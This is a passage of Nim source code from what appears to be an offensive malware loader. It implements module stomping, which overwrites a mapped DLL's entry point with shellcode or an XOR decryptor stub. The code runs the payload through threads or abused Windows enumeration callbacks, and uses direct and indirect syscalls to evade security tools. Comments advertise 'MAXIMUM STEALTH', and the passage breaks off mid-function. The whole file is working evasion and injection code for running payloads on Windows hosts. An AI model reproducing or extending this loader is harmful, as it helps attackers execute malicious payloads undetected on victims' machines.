#═══════════════════════════════════════════════════════════════
# MODULE STOMPING - SELF-INJECTION VIA DLL MAPPING
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_MODULE_STOMPING:
    proc moduleStomp(shellcode: seq[byte], dllPath: string): bool =
      ## Map a sacrificial DLL into current process, stomp entry point with shellcode, execute
      when defined(VERBOSE):
        echo "[*] Starting Module Stomping technique"
        echo &"[*] Sacrificial DLL: {dllPath}"
        echo &"[*] Shellcode size: {shellcode.len} bytes"

      var
        hFile: HANDLE = INVALID_HANDLE_VALUE
        hSection: HANDLE = 0
        hMappedModule: PVOID = nil
        viewSize: SIZE_T = 0
        status: NTSTATUS

      # Step 1: Open DLL file
      hFile = CreateFileW(
        newWideCString(dllPath),
        GENERIC_READ,
        0,
        nil,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        0
      )

      if hFile == INVALID_HANDLE_VALUE:
        when defined(VERBOSE):
          echo &"[!] CreateFileW failed. Error: {GetLastError()}"
        return false

      when defined(VERBOSE):
        echo "[+] Opened DLL file"

      # Step 2: Create section from DLL file (SEC_IMAGE)
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        when defined(VERBOSE):
          when USE_INDIRECT_SYSCALLS:
            echo "[*] Using NtCreateSection (indirect syscall)"
          else:
            echo "[*] Using NtCreateSection (direct syscall)"

        status = NtCreateSection(
          addr hSection,
          ULONG(SECTION_ALL_ACCESS),
          nil,
          nil,
          ULONG(PAGE_READONLY),
          ULONG(SEC_IMAGE),
          hFile
        )

        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtCreateSection failed: {status:#x}"
          CloseHandle(hFile)
          return false
      else:
        # WinAPI fallback - SEC_IMAGE is not supported by CreateFileMappingW
        when defined(VERBOSE):
          echo "[!] Module Stomping requires syscalls (--indirect-syscalls or --direct-syscalls)"
          echo "[!] WinAPI does not support SEC_IMAGE mapping for DLLs"
        CloseHandle(hFile)
        return false

      CloseHandle(hFile)
      hFile = INVALID_HANDLE_VALUE

      when defined(VERBOSE):
        echo "[+] Created section from DLL"

      # Step 3: Map view of section into current process
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        when defined(VERBOSE):
          when USE_INDIRECT_SYSCALLS:
            echo "[*] Using NtMapViewOfSection (indirect syscall)"
          else:
            echo "[*] Using NtMapViewOfSection (direct syscall)"

        status = NtMapViewOfSection(
          hSection,
          GetCurrentProcess(),
          addr hMappedModule,
          ULONG(0),
          SIZE_T(0),
          nil,
          addr viewSize,
          ViewShare,
          ULONG(0),
          ULONG(PAGE_EXECUTE_READWRITE)
        )

        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtMapViewOfSection failed: {status:#x}"
          CloseHandle(hSection)
          return false
      else:
        # WinAPI fallback
        when defined(VERBOSE):
          echo "[*] Using MapViewOfFile (WinAPI)"

        hMappedModule = MapViewOfFile(
          hSection,
          FILE_MAP_ALL_ACCESS or FILE_MAP_EXECUTE,
          0,
          0,
          0
        )

        if hMappedModule == nil:
          when defined(VERBOSE):
            echo &"[!] MapViewOfFile failed. Error: {GetLastError()}"
          CloseHandle(hSection)
          return false

      CloseHandle(hSection)
      hSection = 0

      when defined(VERBOSE):
        echo &"[+] Mapped DLL at: {cast[int](hMappedModule):#x}"

      # Step 4: Parse PE headers to get entry point
      let dosHeader = cast[ptr IMAGE_DOS_HEADER](hMappedModule)
      if dosHeader.e_magic != 0x5A4D:
        when defined(VERBOSE):
          echo "[!] Invalid DOS signature"
        return false

      let ntHeaders = cast[ptr IMAGE_NT_HEADERS](cast[int](hMappedModule) + dosHeader.e_lfanew)
      if ntHeaders.Signature != 0x00004550:
        when defined(VERBOSE):
          echo "[!] Invalid PE signature"
        return false

      let entryRVA = ntHeaders.OptionalHeader.AddressOfEntryPoint
      let entryPoint = cast[PVOID](cast[int](hMappedModule) + entryRVA)

      when defined(VERBOSE):
        echo &"[+] Entry point RVA: {entryRVA:#x}"
        echo &"[+] Entry point address: {cast[int](entryPoint):#x}"

      # Step 5: Verify entry point has enough space for shellcode
      # Find .text section to calculate space
      let firstSection = cast[ptr IMAGE_SECTION_HEADER](cast[int](ntHeaders) + sizeof(IMAGE_NT_HEADERS))
      var textSectionEnd: DWORD = 0

      for i in 0..<int(ntHeaders.FileHeader.NumberOfSections):
        let section = cast[ptr IMAGE_SECTION_HEADER](cast[int](firstSection) + i * sizeof(IMAGE_SECTION_HEADER))
        var sectionName = ""
        for j in 0..<8:
          if section.Name[j] == 0:
            break
          sectionName.add(char(section.Name[j]))

        if sectionName == ".text":
          textSectionEnd = section.VirtualAddress + section.Misc.VirtualSize
          when defined(VERBOSE):
            echo &"[+] .text section: RVA={section.VirtualAddress:#x}, Size={section.Misc.VirtualSize} bytes"
          break

      if textSectionEnd == 0:
        when defined(VERBOSE):
          echo "[!] .text section not found"
        return false

      # Check if shellcode fits between entry point and end of .text
      let spaceAvailable = textSectionEnd - entryRVA
      if spaceAvailable < DWORD(shellcode.len):
        when defined(VERBOSE):
          echo &"[!] Not enough space: available={spaceAvailable}, needed={shellcode.len}"
        return false

      when defined(VERBOSE):
        echo &"[+] Space check passed: {spaceAvailable} bytes available"

      # Step 6: Change entry point to RW
      var oldProtect: DWORD
      if VirtualProtect(entryPoint, SIZE_T(shellcode.len), PAGE_READWRITE, addr oldProtect) == 0:
        when defined(VERBOSE):
          echo &"[!] VirtualProtect (RW) failed. Error: {GetLastError()}"
        return false

      when defined(VERBOSE):
        echo "[+] Changed entry point to RW"

      # Step 7: Write shellcode to entry point
      copyMem(entryPoint, unsafeAddr shellcode[0], shellcode.len)

      when defined(VERBOSE):
        echo &"[+] Wrote {shellcode.len} bytes to entry point"

      # Step 8: Restore memory protection
      var dummy: DWORD
      if VirtualProtect(entryPoint, SIZE_T(shellcode.len), oldProtect, addr dummy) == 0:
        when defined(VERBOSE):
          echo &"[!] VirtualProtect (restore) failed. Error: {GetLastError()}"
        return false

      when defined(VERBOSE):
        echo "[+] Restored memory protection"

      # Step 9: Execute shellcode via thread
      var hThread: HANDLE = 0
      var threadId: DWORD

      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        when defined(VERBOSE):
          when USE_INDIRECT_SYSCALLS:
            echo "[*] Using NtCreateThreadEx (indirect syscall)"
          else:
            echo "[*] Using NtCreateThreadEx (direct syscall)"

        status = NtCreateThreadEx(
          addr hThread,
          THREAD_ALL_ACCESS,
          nil,
          GetCurrentProcess(),
          entryPoint,
          nil,
          0,
          0,
          0,
          0,
          nil
        )

        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtCreateThreadEx failed: {status:#x}"
          return false
      else:
        # WinAPI fallback
        when defined(VERBOSE):
          echo "[*] Using CreateThread (WinAPI)"

        hThread = CreateThread(
          nil,
          0,
          cast[LPTHREAD_START_ROUTINE](entryPoint),
          nil,
          0,
          addr threadId
        )

        if hThread == 0 or hThread == INVALID_HANDLE_VALUE:
          when defined(VERBOSE):
            echo &"[!] CreateThread failed. Error: {GetLastError()}"
          return false

      when defined(VERBOSE):
        echo &"[+] Thread created, executing shellcode from {dllPath}"

      # Wait for completion
      discard WaitForSingleObject(hThread, INFINITE)
      CloseHandle(hThread)

      when defined(VERBOSE):
        echo "[+] Module Stomping complete"

      return true

    # Remote Module Mapping (for Threadless + Module Stomping combination)
    proc mapModuleToProcess(hProcess: HANDLE, dllPath: string): uint64 =
      ## Map a sacrificial DLL into target process and return base address
      when defined(VERBOSE):
        echo &"[*] Mapping {dllPath} into remote process"

      var
        hFile: HANDLE = INVALID_HANDLE_VALUE
        hSection: HANDLE = 0
        hMappedModule: PVOID = nil
        viewSize: SIZE_T = 0
        status: NTSTATUS

      # Step 1: Open DLL file
      hFile = CreateFileW(
        newWideCString(dllPath),
        GENERIC_READ,
        0,
        nil,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        0
      )

      if hFile == INVALID_HANDLE_VALUE:
        when defined(VERBOSE):
          echo &"[!] CreateFileW failed. Error: {GetLastError()}"
        return 0

      # Step 2: Create section from DLL file (SEC_IMAGE)
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtCreateSection(
          addr hSection,
          ULONG(SECTION_ALL_ACCESS),
          nil,
          nil,
          ULONG(PAGE_READONLY),
          ULONG(SEC_IMAGE),
          hFile
        )

        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtCreateSection failed: {status:#x}"
          CloseHandle(hFile)
          return 0
      else:
        when defined(VERBOSE):
          echo "[!] Remote module mapping requires syscalls"
        CloseHandle(hFile)
        return 0

      CloseHandle(hFile)

      # Step 3: Map view of section into TARGET process (not current process!)
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtMapViewOfSection(
          hSection,
          hProcess,  # Target process, not current!
          addr hMappedModule,
          ULONG(0),
          SIZE_T(0),
          nil,
          addr viewSize,
          ViewShare,
          ULONG(0),
          ULONG(PAGE_EXECUTE_READWRITE)
        )

        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtMapViewOfSection failed: {status:#x}"
          CloseHandle(hSection)
          return 0

      CloseHandle(hSection)

      when defined(VERBOSE):
        echo &"[+] Mapped DLL into remote process at 0x{cast[uint64](hMappedModule):016x}"

      return cast[uint64](hMappedModule)

    # Helper: Map DLL and return entry point (for Module Stomping combinations)
    type ModuleStompInfo = object
      hMappedModule: PVOID
      entryPoint: PVOID
      entryRVA: DWORD
      textSectionEnd: DWORD

    proc moduleStompPrepare(dllPath: string, requiredSize: int): tuple[success: bool, info: ModuleStompInfo] =
      ## Map a DLL into current process and return entry point info (without executing)
      when defined(VERBOSE):
        echo "[*] Module Stomping: Preparing DLL mapping"
        echo &"[*] DLL: {dllPath}, Required size: {requiredSize} bytes"

      var
        hFile: HANDLE = INVALID_HANDLE_VALUE
        hSection: HANDLE = 0
        hMappedModule: PVOID = nil
        viewSize: SIZE_T = 0
        status: NTSTATUS
        info: ModuleStompInfo

      # Step 1: Open DLL file
      hFile = CreateFileW(
        newWideCString(dllPath),
        GENERIC_READ,
        0,
        nil,
        OPEN_EXISTING,
        FILE_ATTRIBUTE_NORMAL,
        0
      )

      if hFile == INVALID_HANDLE_VALUE:
        when defined(VERBOSE):
          echo &"[!] CreateFileW failed. Error: {GetLastError()}"
        return (false, info)

      # Step 2: Create section from DLL file (SEC_IMAGE)
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtCreateSection(
          addr hSection,
          ULONG(SECTION_ALL_ACCESS),
          nil,
          nil,
          ULONG(PAGE_READONLY),
          ULONG(SEC_IMAGE),
          hFile
        )

        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtCreateSection failed: {status:#x}"
          CloseHandle(hFile)
          return (false, info)
      else:
        when defined(VERBOSE):
          echo "[!] Module Stomping requires syscalls (--indirect-syscalls or --direct-syscalls)"
          echo "[!] WinAPI does not support SEC_IMAGE mapping for DLLs"
        CloseHandle(hFile)
        return (false, info)

      CloseHandle(hFile)

      # Step 3: Map DLL into current process
      when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
        status = NtMapViewOfSection(
          hSection,
          GetCurrentProcess(),
          addr hMappedModule,
          ULONG(0),
          SIZE_T(0),
          nil,
          addr viewSize,
          ViewShare,
          ULONG(0),
          ULONG(PAGE_EXECUTE_READWRITE)
        )

        if status != 0:
          when defined(VERBOSE):
            echo &"[!] NtMapViewOfSection failed: {status:#x}"
          return (false, info)

      when defined(VERBOSE):
        echo &"[+] DLL mapped at: {cast[int](hMappedModule):#x}"

      # Step 4: Parse PE headers to find entry point
      let dosHeader = cast[ptr IMAGE_DOS_HEADER](hMappedModule)
      let ntHeaders = cast[ptr IMAGE_NT_HEADERS](cast[int](hMappedModule) + dosHeader.e_lfanew)
      let entryRVA = ntHeaders.OptionalHeader.AddressOfEntryPoint
      let entryPoint = cast[PVOID](cast[int](hMappedModule) + entryRVA)

      # Step 5: Find .text section to verify space
      let firstSection = cast[ptr IMAGE_SECTION_HEADER](cast[int](ntHeaders) + sizeof(IMAGE_NT_HEADERS))
      var textSectionEnd: DWORD = 0

      for i in 0..<int(ntHeaders.FileHeader.NumberOfSections):
        let section = cast[ptr IMAGE_SECTION_HEADER](cast[int](firstSection) + i * sizeof(IMAGE_SECTION_HEADER))
        var sectionName = ""
        for j in 0..<8:
          if section.Name[j] == 0:
            break
          sectionName.add(char(section.Name[j]))

        if sectionName == ".text":
          textSectionEnd = section.VirtualAddress + section.Misc.VirtualSize
          break

      if textSectionEnd == 0:
        when defined(VERBOSE):
          echo "[!] .text section not found"
        return (false, info)

      # Verify space
      let spaceAvailable = textSectionEnd - entryRVA
      if spaceAvailable < DWORD(requiredSize):
        when defined(VERBOSE):
          echo &"[!] Not enough space: available={spaceAvailable}, needed={requiredSize}"
        return (false, info)

      when defined(VERBOSE):
        echo &"[+] Entry point: {cast[int](entryPoint):#x}, Space: {spaceAvailable} bytes"

      # Return info
      info.hMappedModule = hMappedModule
      info.entryPoint = entryPoint
      info.entryRVA = entryRVA
      info.textSectionEnd = textSectionEnd

      return (true, info)

    # Module Stomping + Caro-Kann: Stomp entry point with Caro-Kann decryptor stub
    when USE_CARO_KANN:
      proc moduleStompCaroKann(shellcode: seq[byte], dllPath: string, xorKey: uint32): bool =
        ## Module Stomping + Caro-Kann: Map DLL, stomp entry point with decryptor stub
        when defined(VERBOSE):
          echo "[*] Module Stomping + Caro-Kann mode"
          echo &"[*] DLL: {dllPath}"
          echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"

        # Load and patch Caro-Kann stub
        var stubData = loadCaroKannStub()
        when defined(VERBOSE):
          echo &"[*] Loaded Caro-Kann stub: {stubData.len} bytes"

        # Encrypt shellcode
        var encryptedShellcode = xorEncrypt(shellcode, xorKey)

        # Allocate RW memory for encrypted shellcode
        var payloadAddr: PVOID = nil
        var payloadSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          let status1 = NtAllocateVirtualMemory(
            cast[HANDLE](-1),
            addr payloadAddr,
            0,
            addr payloadSize,
            MEM_COMMIT or MEM_RESERVE,
            PAGE_READWRITE
          )
          if status1 != 0:
            when defined(VERBOSE):
              echo &"[!] NtAllocateVirtualMemory failed: {status1:#x}"
            return false

        when defined(VERBOSE):
          echo &"[+] Allocated {payloadSize} bytes for encrypted shellcode at {cast[int](payloadAddr):#x}"

        # Write encrypted shellcode
        copyMem(payloadAddr, unsafeAddr encryptedShellcode[0], encryptedShellcode.len)

        # Prepare Module Stomping (map DLL, get entry point)
        let (success, info) = moduleStompPrepare(dllPath, stubData.len)
        if not success:
          return false

        # Patch stub with shellcode address, size, and XOR key
        patchCaroKannStub(stubData, payloadAddr, encryptedShellcode.len, xorKey)

        # Change entry point to RW
        var oldProtect: DWORD
        if VirtualProtect(info.entryPoint, SIZE_T(stubData.len), PAGE_READWRITE, addr oldProtect) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtect (RW) failed. Error: {GetLastError()}"
          return false

        # Write Caro-Kann stub to entry point
        copyMem(info.entryPoint, unsafeAddr stubData[0], stubData.len)

        when defined(VERBOSE):
          echo &"[+] Wrote {stubData.len} bytes of Caro-Kann stub to {dllPath} entry point"

        # Restore memory protection
        var dummy: DWORD
        if VirtualProtect(info.entryPoint, SIZE_T(stubData.len), oldProtect, addr dummy) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtect (restore) failed. Error: {GetLastError()}"
          return false

        # Execute via thread at entry point
        var hThread: HANDLE = 0
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          let status = NtCreateThreadEx(
            addr hThread,
            THREAD_ALL_ACCESS,
            nil,
            GetCurrentProcess(),
            info.entryPoint,  # Entry point contains Caro-Kann stub
            nil,
            0,
            0,
            0,
            0,
            nil
          )

          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtCreateThreadEx failed: {status:#x}"
            return false

        when defined(VERBOSE):
          echo &"[+] Thread created at stomped entry point - Caro-Kann will decrypt and execute"

        # Wait for completion
        discard WaitForSingleObject(hThread, INFINITE)
        CloseHandle(hThread)

        when defined(VERBOSE):
          echo "[+] Module Stomping + Caro-Kann complete"

        return true

    # Module Stomping + Caro-Kann XOR2: Stomp entry point with inline-generated decryptor stub
    when USE_CARO_INLINE:
      proc moduleStompCaroKannXor2(shellcode: seq[byte], dllPath: string, xorKey: uint32): bool =
        ## Module Stomping + Caro-Kann XOR2: Map DLL, stomp entry point with inline-generated decryptor stub
        when defined(VERBOSE):
          echo "[*] Module Stomping + Caro-Kann XOR2 mode"
          echo &"[*] DLL: {dllPath}"
          echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"

        # Encrypt shellcode with XOR32
        var encryptedShellcode = xorEncrypt32(shellcode, xorKey)
        when defined(VERBOSE):
          echo &"[+] XOR encrypted shellcode: {encryptedShellcode.len} bytes"

        # Allocate RW memory for encrypted shellcode
        var payloadAddr: PVOID = nil
        var payloadSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          let status1 = NtAllocateVirtualMemory(
            cast[HANDLE](-1),
            addr payloadAddr,
            0,
            addr payloadSize,
            MEM_COMMIT or MEM_RESERVE,
            PAGE_READWRITE
          )
          if status1 != 0:
            when defined(VERBOSE):
              echo &"[!] NtAllocateVirtualMemory failed: {status1:#x}"
            return false

        when defined(VERBOSE):
          echo &"[+] Allocated {payloadSize} bytes for encrypted shellcode at {cast[int](payloadAddr):#x}"

        # Write encrypted shellcode
        copyMem(payloadAddr, unsafeAddr encryptedShellcode[0], encryptedShellcode.len)

        # Get function addresses for stub generation
        let sleepAddr = cast[pointer](Sleep)
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          let ntProtectAddr = cast[pointer](NtProtectVirtualMemory)
        else:
          let ntProtectAddr = cast[pointer](VirtualProtect)

        # Generate inline Caro-Kann decryptor stub
        let stubData = generateCaroKannStub(
          shellcodeAddr = payloadAddr,
          shellcodeSize = encryptedShellcode.len,
          xorKey = xorKey,
          sleepTime = CARO_SLEEP_MS,
          sleepAddr = sleepAddr,
          ntProtectAddr = ntProtectAddr
        )

        when defined(VERBOSE):
          echo &"[+] Generated inline Caro-Kann stub: {stubData.len} bytes"

        # Prepare Module Stomping (map DLL, get entry point)
        let (success, info) = moduleStompPrepare(dllPath, stubData.len)
        if not success:
          return false

        # Change entry point to RW
        var oldProtect: DWORD
        if VirtualProtect(info.entryPoint, SIZE_T(stubData.len), PAGE_READWRITE, addr oldProtect) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtect (RW) failed. Error: {GetLastError()}"
          return false

        # Write Caro-Kann stub to entry point
        copyMem(info.entryPoint, unsafeAddr stubData[0], stubData.len)

        when defined(VERBOSE):
          echo &"[+] Wrote {stubData.len} bytes of inline Caro-Kann stub to {dllPath} entry point"

        # Restore memory protection
        var dummy: DWORD
        if VirtualProtect(info.entryPoint, SIZE_T(stubData.len), oldProtect, addr dummy) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtect (restore) failed. Error: {GetLastError()}"
          return false

        # Execute via thread at entry point
        var hThread: HANDLE = 0
        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          let status = NtCreateThreadEx(
            addr hThread,
            THREAD_ALL_ACCESS,
            nil,
            GetCurrentProcess(),
            info.entryPoint,  # Entry point contains Caro-Kann stub
            nil,
            0,
            0,
            0,
            0,
            nil
          )

          if status != 0:
            when defined(VERBOSE):
              echo &"[!] NtCreateThreadEx failed: {status:#x}"
            return false

        when defined(VERBOSE):
          echo &"[+] Thread created at stomped entry point - Caro-Kann XOR2 will decrypt and execute"

        # Wait for completion
        discard WaitForSingleObject(hThread, INFINITE)
        CloseHandle(hThread)

        when defined(VERBOSE):
          echo "[+] Module Stomping + Caro-Kann XOR2 complete"

        return true

    # Module Stomping + Callback: Use stomped entry point as callback function
    proc moduleStompCallback(shellcode: seq[byte], dllPath: string, callbackType: string): bool =
      ## Module Stomping + Callback: Stomp entry point, execute via callback
      when defined(VERBOSE):
        echo "[*] Module Stomping + Callback mode"
        echo &"[*] DLL: {dllPath}"
        echo &"[*] Callback: {callbackType}"

      # Prepare Module Stomping (map DLL, get entry point)
      let (success, info) = moduleStompPrepare(dllPath, shellcode.len)
      if not success:
        return false

      # Change entry point to RW
      var oldProtect: DWORD
      if VirtualProtect(info.entryPoint, SIZE_T(shellcode.len), PAGE_READWRITE, addr oldProtect) == 0:
        when defined(VERBOSE):
          echo &"[!] VirtualProtect (RW) failed. Error: {GetLastError()}"
        return false

      # Write shellcode to entry point
      copyMem(info.entryPoint, unsafeAddr shellcode[0], shellcode.len)

      when defined(VERBOSE):
        echo &"[+] Wrote {shellcode.len} bytes to {dllPath} entry point"

      # Restore memory protection
      var dummy: DWORD
      if VirtualProtect(info.entryPoint, SIZE_T(shellcode.len), oldProtect, addr dummy) == 0:
        when defined(VERBOSE):
          echo &"[!] VirtualProtect (restore) failed. Error: {GetLastError()}"
        return false

      # Execute via callback using stomped entry point
      when USE_ENUM_MONITORS:
        when defined(VERBOSE):
          echo "[*] Calling EnumDisplayMonitors with stomped entry point as callback"
        if EnumDisplayMonitors(0, nil, cast[MONITORENUMPROC](info.entryPoint), 0) == 0:
          when defined(VERBOSE):
            echo &"[!] EnumDisplayMonitors failed. Error: {GetLastError()}"
          return false

      when USE_ENUM_FONTS:
        when defined(VERBOSE):
          echo "[*] Calling EnumFontFamiliesA with stomped entry point as callback"
        var hdc = GetDC(0)
        if hdc == 0:
          when defined(VERBOSE):
            echo &"[!] GetDC failed. Error: {GetLastError()}"
          return false

        if EnumFontFamiliesA(hdc, nil, cast[FONTENUMPROCA](info.entryPoint), 0) == 0:
          when defined(VERBOSE):
            echo &"[!] EnumFontFamiliesA failed. Error: {GetLastError()}"
          discard ReleaseDC(0, hdc)
          return false

        discard ReleaseDC(0, hdc)

      when USE_ENUM_LOCALES:
        when defined(VERBOSE):
          echo "[*] Calling EnumSystemLocalesA with stomped entry point as callback"
        if EnumSystemLocalesA(cast[LOCALE_ENUMPROCA](info.entryPoint), 0) == 0:
          when defined(VERBOSE):
            echo &"[!] EnumSystemLocalesA failed. Error: {GetLastError()}"
          return false

      when defined(VERBOSE):
        echo "[+] Module Stomping + Callback complete (shellcode executed via callback)"

      return true

    # Module Stomping + Caro-Kann + Callback: TRIPLE MAXIMUM STEALTH!
    when USE_CARO_KANN:
      proc moduleStompCaroKannCallback(shellcode: seq[byte], dllPath: string, xorKey: uint32, callbackType: string): bool =
        ## Module Stomping + Caro-Kann + Callback: Ultimate stealth combination
        when defined(VERBOSE):
          echo "[*] Module Stomping + Caro-Kann + Callback mode (MAXIMUM STEALTH!)"
          echo &"[*] DLL: {dllPath}"
          echo &"[*] Callback: {callbackType}"
          echo &"[*] Decryptor will sleep {CARO_SLEEP_MS}ms before decryption"

        # Load and patch Caro-Kann stub
        var stubData = loadCaroKannStub()
        when defined(VERBOSE):
          echo &"[*] Loaded Caro-Kann stub: {stubData.len} bytes"

        # Encrypt shellcode
        var encryptedShellcode = xorEncrypt(shellcode, xorKey)

        # Allocate RW memory for encrypted shellcode
        var payloadAddr: PVOID = nil
        var payloadSize: SIZE_T = cast[SIZE_T](encryptedShellcode.len)

        when USE_DIRECT_SYSCALLS or USE_INDIRECT_SYSCALLS or USE_HWBP_SYSCALLS:
          let status1 = NtAllocateVirtualMemory(
            cast[HANDLE](-1),
            addr payloadAddr,
            0,
            addr payloadSize,
            MEM_COMMIT or MEM_RESERVE,
            PAGE_READWRITE
          )
          if status1 != 0:
            when defined(VERBOSE):
              echo &"[!] NtAllocateVirtualMemory failed: {status1:#x}"
            return false

        when defined(VERBOSE):
          echo &"[+] Allocated {payloadSize} bytes for encrypted shellcode at {cast[int](payloadAddr):#x}"

        # Write encrypted shellcode
        copyMem(payloadAddr, unsafeAddr encryptedShellcode[0], encryptedShellcode.len)

        # Prepare Module Stomping (map DLL, get entry point)
        let (success, info) = moduleStompPrepare(dllPath, stubData.len)
        if not success:
          return false

        # Patch stub with shellcode address, size, and XOR key
        patchCaroKannStub(stubData, payloadAddr, encryptedShellcode.len, xorKey)

        # Change entry point to RW
        var oldProtect: DWORD
        if VirtualProtect(info.entryPoint, SIZE_T(stubData.len), PAGE_READWRITE, addr oldProtect) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtect (RW) failed. Error: {GetLastError()}"
          return false

        # Write Caro-Kann stub to entry point
        copyMem(info.entryPoint, unsafeAddr stubData[0], stubData.len)

        when defined(VERBOSE):
          echo &"[+] Wrote {stubData.len} bytes of Caro-Kann stub to {dllPath} entry point"

        # Restore memory protection
        var dummy: DWORD
        if VirtualProtect(info.entryPoint, SIZE_T(stubData.len), oldProtect, addr dummy) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtect (restore) failed. Error: {GetLastError()}"
          return false

        # Execute via callback using stomped entry point (contains Caro-Kann stub)
        when USE_ENUM_MONITORS:
          when defined(VERBOSE):
            echo "[*] Calling EnumDisplayMonitors with Caro-Kann stub as callback"
          if EnumDisplayMonitors(0, nil, cast[MONITORENUMPROC](info.entryPoint), 0) == 0:
            when defined(VERBOSE):
              echo &"[!] EnumDisplayMonitors failed. Error: {GetLastError()}"
            return false

        when USE_ENUM_FONTS:
          when defined(VERBOSE):
            echo "[*] Calling EnumFontFamiliesA with Caro-Kann stub as callback"
          var hdc = GetDC(0)
          if hdc == 0:
            when defined(VERBOSE):
              echo &"[!] GetDC failed. Error: {GetLastError()}"
            return false

          if EnumFontFamiliesA(hdc, nil, cast[FONTENUMPROCA](info.entryPoint), 0) == 0:
            when defined(VERBOSE):
              echo &"[!] EnumFontFamiliesA failed. Error: {GetLastError()}"
            discard ReleaseDC(0, hdc)
            return false

          discard ReleaseDC(0, hdc)

        when USE_ENUM_LOCALES:
          when defined(VERBOSE):
            echo "[*] Calling EnumSystemLocalesA with Caro-Kann stub as callback"
          if EnumSystemLocalesA(cast[LOCALE_ENUMPROCA](info.entryPoint), 0) == 0:
            when defined(VERBOSE):
              echo &"[!] EnumSystemLocalesA failed. Error: {GetLastError()}"
            return false

        when defined(VERBOSE):
          echo "[+] Module Stomping + Caro-Kann + Callback complete (MAXIMUM STEALTH!)"

        return true

    # Module Stomping + Callback Chain: Stomp entry point, execute via 14-level callback chain
    when USE_CALLBACK_CHAIN:
      proc moduleStompCallbackChain*(shellcode: seq[byte], dllPath: string): bool =
        ## Module Stomping + Callback Chain: Ultimate stealth combination
        ## Flow: 14 callbacks → Stomped DLL entry point → Shellcode

        when defined(VERBOSE):
          echo "[*] Module Stomping + Callback Chain"
          echo &"[*] Target DLL: {dllPath}"

        # Prepare Module Stomping (map DLL, get entry point)
        let (success, info) = moduleStompPrepare(dllPath, shellcode.len)
        if not success:
          return false

        # Change entry point to RW (mapped DLLs require VirtualProtect, not syscalls)
        var oldProtect: DWORD
        if VirtualProtect(info.entryPoint, SIZE_T(shellcode.len),
                         PAGE_READWRITE, addr oldProtect) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtect (RW) failed. Error: {GetLastError()}"
          return false

        # Write shellcode to entry point
        copyMem(info.entryPoint, unsafeAddr shellcode[0], shellcode.len)

        when defined(VERBOSE):
          echo &"[+] Wrote {shellcode.len} bytes to {dllPath} entry point"

        # Restore memory protection
        var dummy: DWORD
        if VirtualProtect(info.entryPoint, SIZE_T(shellcode.len),
                         oldProtect, addr dummy) == 0:
          when defined(VERBOSE):
            echo &"[!] VirtualProtect (restore) failed. Error: {GetLastError()}"
          return false

        when defined(VERBOSE):
          echo &"[+] Shellcode written to DLL entry point: {cast[uint](info.entryPoint):X}"
          echo "[*] Starting callback chain..."

        # Execute via callback chain (entry point contains shellcode)
        if not executeViaCallbackChain(info.entryPoint, shellcode.len):
          when defined(VERBOSE):
            echo "[!] Callback chain execution failed"
          return false

        when defined(VERBOSE):
          echo "[+] Module Stomping + Callback Chain complete"

        return true

      # Triple combo: Module Stomp + Caro-Kann + Callback Chain
      when USE_CARO_INLINE:
        proc moduleStompCaroInlineCallbackChain*(shellcode: seq[byte], dllPath: string,
                                                 xorKey: uint32): bool =
          ## MAXIMUM STEALTH: Module Stomp + Caro-Inline + Callback Chain
          ## Flow: 14 callbacks → Stomped DLL entry (Caro-Inline stub) → Sleep → Decrypt → Execute

          when defined(VERBOSE):
            echo "[*] MAXIMUM STEALTH: Module Stomp + Caro-Inline + Callback Chain"
            echo &"[*] Target DLL: {dllPath}"

          # Generate Caro-Inline stub
          let (stubAddr, stubSize) = setupCaroKannXor2(shellcode, xorKey, CARO_SLEEP_MS)
          if stubAddr == nil:
            when defined(VERBOSE):
              echo "[!] setupCaroKannXor2 failed"
            return false

          when defined(VERBOSE):
            echo &"[+] Caro-Inline stub: {stubSize} bytes at {cast[uint](stubAddr):X}"

          # Get stub bytes
          var stubBytes = newSeq[byte](stubSize)
          copyMem(addr stubBytes[0], stubAddr, stubSize)

          # Prepare Module Stomping
          let (success, info) = moduleStompPrepare(dllPath, stubSize)
          if not success:
            return false

          # Stomp DLL entry point with Caro-Inline stub (mapped DLLs require VirtualProtect)
